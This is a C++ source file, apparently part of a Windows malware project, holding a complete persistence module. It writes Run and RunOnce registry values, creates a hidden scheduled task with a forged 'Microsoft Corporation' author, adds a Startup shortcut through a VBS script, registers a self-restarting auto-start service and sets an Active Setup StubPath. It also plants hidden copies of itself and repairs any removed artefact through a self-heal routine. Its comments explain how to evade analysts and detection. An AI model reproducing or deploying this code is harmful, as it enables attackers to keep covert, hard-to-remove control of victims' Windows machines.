// src/PersistenceManager.cpp
#include <string>
#include <vector>
#include <windows.h>
#include <winsvc.h>
#include <iostream>
#include <random>
#include <shellapi.h>
#include <shlobj.h>
#include <cstdio>

#include "../include/PersistenceManager.h"
#include "../include/Config.h"

namespace {

std::string EscapeXml(const std::string& s) {
    std::string out;
    out.reserve(s.size());
    for (char c : s) {
        switch (c) {
        case '&': out += "&amp;"; break;
        case '<': out += "&lt;"; break;
        case '>': out += "&gt;"; break;
        case '"': out += "&quot;"; break;
        default: out += c;
        }
    }
    return out;
}

bool FileExists(const std::string& path) {
    return GetFileAttributesA(path.c_str()) != INVALID_FILE_ATTRIBUTES;
}

std::string EnvVar(const char* name) {
    char buf[512] = {0};
    DWORD n = GetEnvironmentVariableA(name, buf, sizeof(buf));
    return (n > 0 && n < sizeof(buf)) ? std::string(buf) : std::string();
}

// schtasks exige XML en UTF-16LE con BOM; escribirlo con ofstream (ANSI) hacia
// que el parser rechazara el fichero aunque la cabecera dijera "UTF-16".
bool WriteUtf16File(const std::string& path, const std::wstring& text) {
    HANDLE h = CreateFileA(path.c_str(), GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        return false;
    }
    const WORD bom = 0xFEFF;
    DWORD written = 0;
    bool ok = WriteFile(h, &bom, sizeof(bom), &written, NULL) != FALSE;
    if (ok) {
        ok = WriteFile(h, text.data(), static_cast<DWORD>(text.size() * sizeof(wchar_t)),
                       &written, NULL) != FALSE;
    }
    CloseHandle(h);
    return ok;
}

std::wstring Widen(const std::string& s) {
    if (s.empty()) {
        return std::wstring();
    }
    const int n = MultiByteToWideChar(CP_ACP, 0, s.c_str(), static_cast<int>(s.size()), NULL, 0);
    std::wstring out(static_cast<size_t>(n), L'\0');
    MultiByteToWideChar(CP_ACP, 0, s.c_str(), static_cast<int>(s.size()), &out[0], n);
    return out;
}

bool RunHidden(const std::string& cmdLine) {
    STARTUPINFOA si = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    PROCESS_INFORMATION pi = {};
    std::vector<char> buf(cmdLine.begin(), cmdLine.end());
    buf.push_back('\0');

    if (!CreateProcessA(NULL, buf.data(), NULL, NULL, FALSE, CREATE_NO_WINDOW,
                        NULL, NULL, &si, &pi)) {
        return false;
    }
    WaitForSingleObject(pi.hProcess, 20000);
    DWORD code = 1;
    GetExitCodeProcess(pi.hProcess, &code);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
    return code == 0;
}

std::string BuildTaskXml(const std::string& command, const std::string& args, bool asSystem,
                         bool includeLogon) {
    const std::string taskName = EscapeXml(Config::Name("AppSync"));
    const std::string author = "Microsoft Corporation";

    // Hora de arranque derivada del tag: no todas las maquinas a las 09:00.
    const std::string tag = Config::InstanceTag();
    int hour = 8;
    int minute = 0;
    if (tag.size() >= 4) {
        hour = 8 + (std::stoi(tag.substr(0, 2), nullptr, 16) % 10);
        minute = std::stoi(tag.substr(2, 2), nullptr, 16) % 60;
    }
    char startBoundary[32] = {0};
    sprintf_s(startBoundary, "2024-01-01T%02d:%02d:00", hour, minute);

    std::string xml;
    xml.reserve(2048);
    xml += "<?xml version=\"1.0\" encoding=\"UTF-16\"?>";
    xml += "<Task version=\"1.2\" xmlns=\"http://schemas.microsoft.com/windows/2004/02/mit/task\">";
    xml += "<RegistrationInfo><Author>" + author + "</Author>";
    xml += "<Description>Keeps application data in sync across devices.</Description>";
    xml += "<URI>\\" + taskName + "</URI></RegistrationInfo>";

    xml += "<Triggers>";
    if (includeLogon) {
        if (asSystem) {
            // SYSTEM no tiene "logon" interactivo: el disparador correcto es el arranque.
            xml += "<BootTrigger><Enabled>true</Enabled><Delay>PT2M</Delay></BootTrigger>";
        } else {
            xml += "<LogonTrigger><Enabled>true</Enabled><Delay>PT1M</Delay></LogonTrigger>";
        }
    }
    xml += "<CalendarTrigger><StartBoundary>" + std::string(startBoundary) + "</StartBoundary>";
    xml += "<Enabled>true</Enabled><ScheduleByDay><DaysInterval>1</DaysInterval></ScheduleByDay>";
    xml += "</CalendarTrigger></Triggers>";


    xml += "<Principals><Principal id=\"Author\">";
    if (asSystem) {
        // S-1-5-18 + InteractiveToken era incoherente y hacia fallar el alta.
        xml += "<UserId>S-1-5-18</UserId>";
        xml += "<LogonType>ServiceAccount</LogonType>";
        xml += "<RunLevel>HighestAvailable</RunLevel>";
    } else {
        const std::string domain = EnvVar("USERDOMAIN");
        const std::string user = EnvVar("USERNAME");
        const std::string full = domain.empty() ? user : domain + "\\" + user;
        xml += "<UserId>" + EscapeXml(full) + "</UserId>";
        xml += "<LogonType>InteractiveToken</LogonType>";
    }
    xml += "</Principal></Principals>";

    xml += "<Settings>";
    xml += "<MultipleInstancesPolicy>IgnoreNew</MultipleInstancesPolicy>";
    xml += "<DisallowStartIfOnBatteries>false</DisallowStartIfOnBatteries>";
    xml += "<StopIfGoingOnBatteries>false</StopIfGoingOnBatteries>";
    xml += "<AllowHardTerminate>true</AllowHardTerminate>";
    xml += "<StartWhenAvailable>true</StartWhenAvailable>";
    xml += "<RunOnlyIfNetworkAvailable>false</RunOnlyIfNetworkAvailable>";
    xml += "<IdleSettings><StopOnIdleEnd>false</StopOnIdleEnd>";
    xml += "<RestartOnIdle>false</RestartOnIdle></IdleSettings>";
    xml += "<AllowStartOnDemand>true</AllowStartOnDemand>";
    xml += "<Enabled>true</Enabled><Hidden>true</Hidden>";
    xml += "<RunOnlyIfIdle>false</RunOnlyIfIdle><WakeToRun>false</WakeToRun>";
    xml += "<ExecutionTimeLimit>PT0S</ExecutionTimeLimit><Priority>7</Priority>";
    xml += "</Settings>";

    xml += "<Actions Context=\"Author\"><Exec>";
    xml += "<Command>" + EscapeXml(command) + "</Command>";
    if (!args.empty()) {
        xml += "<Arguments>" + EscapeXml(args) + "</Arguments>";
    }
    xml += "</Exec></Actions></Task>";
    return xml;
}

} // namespace

PersistenceManager::PersistenceManager()
    : installed(false) {
    malwarePath = GetCurrentExecutablePath();
}

PersistenceManager::PersistenceManager(const std::string& path)
    : malwarePath(path), installed(false) {}

std::string PersistenceManager::GetCurrentExecutablePath() const {
    char path[MAX_PATH] = {0};
    if (GetModuleFileNameA(NULL, path, MAX_PATH)) {
        return std::string(path);
    }
    return std::string();
}

bool PersistenceManager::IsProcessElevated() {
    BOOL isElevated = FALSE;
    HANDLE token = NULL;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token)) {
        TOKEN_ELEVATION elevation;
        DWORD size = 0;
        if (GetTokenInformation(token, TokenElevation, &elevation, sizeof(elevation), &size)) {
            isElevated = elevation.TokenIsElevated;
        }
        CloseHandle(token);
    }
    return isElevated != FALSE;
}

void PersistenceManager::SetMalwarePath(const std::string& path) { malwarePath = path; }
std::string PersistenceManager::GetMalwarePath() const { return malwarePath; }
bool PersistenceManager::IsInstalled() const { return installed; }

// ==================== BACKUPS ====================

std::vector<std::string> PersistenceManager::BackupPaths() const {
    std::vector<std::string> paths;
    const std::string fileName = Config::Name("sync") + ".dat";

    // ProgramData es el sitio mas discreto pero su ACL solo da lectura a Users:
    // sin admin la creacion falla y simplemente se omite.
    char common[MAX_PATH] = {0};
    if (SHGetFolderPathA(NULL, CSIDL_COMMON_APPDATA, NULL, 0, common) == S_OK) {
        paths.push_back(std::string(common) + "\\Microsoft\\DeviceSync\\" + fileName);
    }
    // Estos dos siempre son escribibles por el usuario.
    char local[MAX_PATH] = {0};
    if (SHGetFolderPathA(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, local) == S_OK) {
        paths.push_back(std::string(local) + "\\Microsoft\\DeviceSync\\" + fileName);
    }
    char roaming[MAX_PATH] = {0};
    if (SHGetFolderPathA(NULL, CSIDL_APPDATA, NULL, 0, roaming) == S_OK) {
        paths.push_back(std::string(roaming) + "\\Microsoft\\DeviceSync\\" + fileName);
    }
    return paths;
}

bool PersistenceManager::CreateShadowCopies() {
    bool any = false;
    for (const auto& location : BackupPaths()) {
        const size_t pos = location.find_last_of('\\');
        if (pos != std::string::npos) {
            const std::string dir = location.substr(0, pos);
            // Crear toda la jerarquia (CreateDirectoryA solo crea un nivel).
            std::string partial;
            for (size_t i = 0; i < dir.size(); ++i) {
                partial += dir[i];
                if (dir[i] == '\\' || i + 1 == dir.size()) {
                    if (partial.size() > 3) {
                        CreateDirectoryA(partial.c_str(), NULL);
                    }
                }
            }
        }
        if (CopyFileA(malwarePath.c_str(), location.c_str(), FALSE)) {
            SetFileAttributesA(location.c_str(), FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM);
            std::cout << "[PERSIST] Copia creada: " << location << std::endl;
            any = true;
        }
    }
    return any;
}

// ==================== REGISTRO ====================

bool PersistenceManager::InstallViaRegistry() {
    const std::string valueName = Config::Name("AppSync");
    const struct {
        HKEY root;
        const char* subKey;
    } locations[] = {
        { HKEY_CURRENT_USER,  "Software\\Microsoft\\Windows\\CurrentVersion\\Run" },
        { HKEY_CURRENT_USER,  "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce" },
        { HKEY_LOCAL_MACHINE, "Software\\Microsoft\\Windows\\CurrentVersion\\Run" },
    };

    bool any = false;
    for (const auto& loc : locations) {
        HKEY hKey = NULL;
        if (RegOpenKeyExA(loc.root, loc.subKey, 0, KEY_WRITE, &hKey) != ERROR_SUCCESS) {
            continue;   // HKLM sin admin simplemente se omite
        }
        const std::string command = "\"" + malwarePath + "\"";
        const LONG rc = RegSetValueExA(hKey, valueName.c_str(), 0, REG_SZ,
                                       reinterpret_cast<const BYTE*>(command.c_str()),
                                       static_cast<DWORD>(command.size() + 1));
        RegCloseKey(hKey);

        if (rc == ERROR_SUCCESS) {
            std::cout << "[PERSIST] Registro: " << loc.subKey << std::endl;
            any = true;
        }
    }
    return any;
}

// ==================== TAREA PROGRAMADA ====================

bool PersistenceManager::InstallViaTaskScheduler() {
    const std::string taskName = Config::Name("AppSync");
    const bool asSystem = IsProcessElevated();
    const std::string xmlPath = EnvVar("TEMP") + "\\" + Config::Name("sync") + ".xml";

    std::string args;
    if (Config::LabMode) {
        args = "--lab";
    }

    auto tryCreate = [&](bool includeLogon) {
        const std::string xml = BuildTaskXml(malwarePath, args, asSystem, includeLogon);
        if (!WriteUtf16File(xmlPath, Widen(xml))) {
            return false;
        }
        const bool ok = RunHidden("schtasks.exe /create /tn \"" + taskName +
                                  "\" /xml \"" + xmlPath + "\" /f");
        DeleteFileA(xmlPath.c_str());
        return ok;
    };

    bool ok = tryCreate(true);
    if (!ok) {
        // Hay entornos que rechazan el trigger de logon/arranque (politica,
        // cuenta Microsoft, permisos). El de calendario suele pasar.
        std::cout << "[PERSIST] Trigger de logon rechazado, reintentando solo calendario" << std::endl;
        ok = tryCreate(false);
    }

    if (ok) {
        std::cout << "[PERSIST] Tarea programada: " << taskName << std::endl;
    } else {
        std::cerr << "[PERSIST] schtasks rechazo la tarea" << std::endl;
    }
    return ok;
}

bool PersistenceManager::TaskExists() const {
    return RunHidden("schtasks.exe /query /tn \"" + Config::Name("AppSync") + "\"");
}

// ==================== CARPETA DE INICIO ====================

bool PersistenceManager::InstallViaStartupFolder() {
    char startupPath[MAX_PATH] = {0};
    if (SHGetFolderPathA(NULL, CSIDL_STARTUP, NULL, 0, startupPath) != S_OK) {
        return false;
    }

    const std::string shortcutPath = std::string(startupPath) + "\\" + Config::Name("AppSync") + ".lnk";
    const std::string scriptPath = EnvVar("TEMP") + "\\" + Config::Name("sync") + ".vbs";

    std::string vbs;
    vbs += "Set oWS = WScript.CreateObject(\"WScript.Shell\")\n";
    vbs += "Set oLink = oWS.CreateShortcut(\"" + shortcutPath + "\")\n";
    vbs += "oLink.TargetPath = \"" + malwarePath + "\"\n";
    vbs += "oLink.WindowStyle = 7\n";
    vbs += "oLink.Save\n";

    FILE* f = nullptr;
    if (fopen_s(&f, scriptPath.c_str(), "w") != 0 || !f) {
        return false;
    }
    fwrite(vbs.data(), 1, vbs.size(), f);
    fclose(f);

    // Se espera al proceso: antes se borraba el .vbs al segundo y competia
    // con wscript, asi que el acceso directo a veces no llegaba a crearse.
    STARTUPINFOA si = {};
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = {};
    std::string cmd = "wscript.exe \"" + scriptPath + "\"";
    std::vector<char> buf(cmd.begin(), cmd.end());
    buf.push_back('\0');

    bool created = false;
    if (CreateProcessA(NULL, buf.data(), NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 15000);
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
        created = FileExists(shortcutPath);
    }
    DeleteFileA(scriptPath.c_str());

    if (created) {
        std::cout << "[PERSIST] Acceso directo en Inicio" << std::endl;
    }
    return created;
}

// ==================== SERVICIO ====================

bool PersistenceManager::RegisterGuardian() {
    const std::string serviceName = Config::Name("AppSyncSvc");
    const std::string displayName = "AppSync Device Service";

    SC_HANDLE scm = OpenSCManager(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!scm) {
        return false;
    }

    SC_HANDLE service = CreateServiceA(
        scm,
        serviceName.c_str(),
        displayName.c_str(),
        SERVICE_ALL_ACCESS,
        SERVICE_WIN32_OWN_PROCESS,
        SERVICE_AUTO_START,
        SERVICE_ERROR_NORMAL,
        malwarePath.c_str(),
        NULL, NULL, NULL, NULL, NULL);

    if (!service && GetLastError() == ERROR_SERVICE_EXISTS) {
        service = OpenServiceA(scm, serviceName.c_str(), SERVICE_ALL_ACCESS);
    }

    bool ok = false;
    if (service) {
        SERVICE_FAILURE_ACTIONS failureActions = {};
        SC_ACTION actions[3] = {};
        actions[0].Type = SC_ACTION_RESTART;
        actions[0].Delay = 60000;
        actions[1].Type = SC_ACTION_RESTART;
        actions[1].Delay = 120000;
        actions[2].Type = SC_ACTION_RESTART;
        actions[2].Delay = 0;
        failureActions.dwResetPeriod = 86400;
        failureActions.cActions = 3;
        failureActions.lpsaActions = actions;
        ChangeServiceConfig2(service, SERVICE_CONFIG_FAILURE_ACTIONS, &failureActions);

        ok = StartService(service, 0, NULL) != FALSE;
        if (!ok && GetLastError() == ERROR_SERVICE_ALREADY_RUNNING) {
            ok = true;
        }
        CloseServiceHandle(service);
    }
    CloseServiceHandle(scm);

    if (ok) {
        std::cout << "[PERSIST] Servicio creado: " << serviceName << std::endl;
    }
    return ok;
}

// ==================== ACTIVE SETUP ====================

bool PersistenceManager::InstallViaActiveSetup() {
    // Vector clasico: se ejecuta en el primer logon de cada usuario y no vive
    // en Run/RunOnce, donde mira casi todo el mundo.
    if (!IsProcessElevated()) {
        return false;
    }
    const std::string subKey =
        "SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{" + Config::Name("AppSync") + "}";

    HKEY hKey = NULL;
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE, subKey.c_str(), 0, NULL, 0,
                        KEY_WRITE, NULL, &hKey, NULL) != ERROR_SUCCESS) {
        return false;
    }

    const std::string command = "\"" + malwarePath + "\"";
    const char* version = "1,0,0,0";
    RegSetValueExA(hKey, "StubPath", 0, REG_SZ,
                   reinterpret_cast<const BYTE*>(command.c_str()),
                   static_cast<DWORD>(command.size() + 1));
    RegSetValueExA(hKey, "Version", 0, REG_SZ,
                   reinterpret_cast<const BYTE*>(version),
                   static_cast<DWORD>(strlen(version) + 1));
    RegCloseKey(hKey);

    std::cout << "[PERSIST] Active Setup instalado" << std::endl;
    return true;
}

// ==================== INSTALACION / DESINSTALACION ====================

bool PersistenceManager::Install() {
    std::cout << "[PERSIST] Instalando persistencia..." << std::endl;

    bool any = false;
    auto jitter = [] { Sleep(150 + (GetTickCount() % 600)); };

    if (InstallViaRegistry()) { any = true; }
    jitter();
    if (InstallViaTaskScheduler()) { any = true; }
    jitter();
    if (InstallViaStartupFolder()) { any = true; }
    if (CreateShadowCopies()) { any = true; }

    if (IsProcessElevated()) {
        jitter();
        if (RegisterGuardian()) { any = true; }
        if (InstallViaActiveSetup()) { any = true; }
    }

    installed = any;
    return any;
}

bool PersistenceManager::Uninstall() {
    std::cout << "[PERSIST] Desinstalando persistencia..." << std::endl;

    const std::string valueName = Config::Name("AppSync");
    for (HKEY root : { HKEY_CURRENT_USER, HKEY_LOCAL_MACHINE }) {
        for (const char* subKey : { "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                                    "Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce" }) {
            HKEY hKey = NULL;
            if (RegOpenKeyExA(root, subKey, 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
                RegDeleteValueA(hKey, valueName.c_str());
                RegCloseKey(hKey);
            }
        }
    }

    RunHidden("schtasks.exe /delete /tn \"" + Config::Name("AppSync") + "\" /f");

    char startupPath[MAX_PATH] = {0};
    if (SHGetFolderPathA(NULL, CSIDL_STARTUP, NULL, 0, startupPath) == S_OK) {
        DeleteFileA((std::string(startupPath) + "\\" + Config::Name("AppSync") + ".lnk").c_str());
    }

    for (const auto& backup : BackupPaths()) {
        SetFileAttributesA(backup.c_str(), FILE_ATTRIBUTE_NORMAL);
        DeleteFileA(backup.c_str());
    }
    // Borrar tambien las carpetas si quedaron vacias: una carpeta "DeviceSync"
    // sin contenido sigue siendo un artefacto visible para un analista.
    for (const auto& backup : BackupPaths()) {
        const size_t pos = backup.find_last_of('\\');
        if (pos == std::string::npos) {
            continue;
        }
        const std::string dir = backup.substr(0, pos);
        if (!RemoveDirectoryA(dir.c_str()) && GetLastError() == ERROR_ACCESS_DENIED) {
            std::cout << "[PERSIST] " << dir << " requiere admin para borrarse" << std::endl;
        }
    }

    const std::string serviceName = Config::Name("AppSyncSvc");
    SC_HANDLE scm = OpenSCManager(NULL, NULL, SC_MANAGER_CONNECT);
    if (scm) {
        SC_HANDLE service = OpenServiceA(scm, serviceName.c_str(), DELETE);
        if (service) {
            DeleteService(service);
            CloseServiceHandle(service);
        }
        CloseServiceHandle(scm);
    }

    RegDeleteTreeA(HKEY_LOCAL_MACHINE,
        ("SOFTWARE\\Microsoft\\Active Setup\\Installed Components\\{" + Config::Name("AppSync") + "}").c_str());

    installed = false;
    return true;
}

int PersistenceManager::VerifyPersistence() const {
    int mask = 0;

    HKEY hKey = NULL;
    if (RegOpenKeyExA(HKEY_CURRENT_USER,
                      "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                      0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        char value[MAX_PATH] = {0};
        DWORD size = sizeof(value);
        if (RegQueryValueExA(hKey, Config::Name("AppSync").c_str(), NULL, NULL,
                             reinterpret_cast<LPBYTE>(value), &size) == ERROR_SUCCESS) {
            mask |= 1;
        }
        RegCloseKey(hKey);
    }

    if (TaskExists()) {
        mask |= 2;
    }
    for (const auto& backup : BackupPaths()) {
        if (FileExists(backup)) {
            mask |= 4;
            break;
        }
    }
    char startupPath[MAX_PATH] = {0};
    if (SHGetFolderPathA(NULL, CSIDL_STARTUP, NULL, 0, startupPath) == S_OK &&
        FileExists(std::string(startupPath) + "\\" + Config::Name("AppSync") + ".lnk")) {
        mask |= 8;
    }
    return mask;
}

bool PersistenceManager::CheckInstallation() const {
    return VerifyPersistence() != 0;
}

bool PersistenceManager::IsAlive() const {
    // Antes comprobaba el propio proceso (siempre STILL_ACTIVE) y por eso el
    // auto-curacion nunca se disparaba. Ahora mira artefactos reales, pero sin
    // lanzar schtasks: esto se llama cada 30 s y crear un proceso cada vez es
    // ruido innecesario (y una senal por si mismo).
    HKEY hKey = NULL;
    if (RegOpenKeyExA(HKEY_CURRENT_USER,
                      "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                      0, KEY_READ, &hKey) == ERROR_SUCCESS) {
        const LONG rc = RegQueryValueExA(hKey, Config::Name("AppSync").c_str(),
                                         NULL, NULL, NULL, NULL);
        RegCloseKey(hKey);
        if (rc == ERROR_SUCCESS) {
            return true;
        }
    }
    for (const auto& backup : BackupPaths()) {
        if (FileExists(backup)) {
            return true;
        }
    }
    return false;
}

bool PersistenceManager::SelfHeal() {
    if (!FileExists(malwarePath)) {
        std::cout << "[PERSIST] Ejecutable ausente, restaurando desde copia..." << std::endl;
        for (const auto& backup : BackupPaths()) {
            if (FileExists(backup) && CopyFileA(backup.c_str(), malwarePath.c_str(), FALSE)) {
                break;
            }
        }
    }

    const int mask = VerifyPersistence();
    bool any = false;

    if (!(mask & 1) && InstallViaRegistry()) { any = true; }
    if (!(mask & 2) && InstallViaTaskScheduler()) { any = true; }
    if (!(mask & 4) && CreateShadowCopies()) { any = true; }
    if (!(mask & 8) && InstallViaStartupFolder()) { any = true; }

    if (any) {
        std::cout << "[PERSIST] Persistencia reparada (mask=" << mask << ")" << std::endl;
    }
    return any || mask != 0;
}
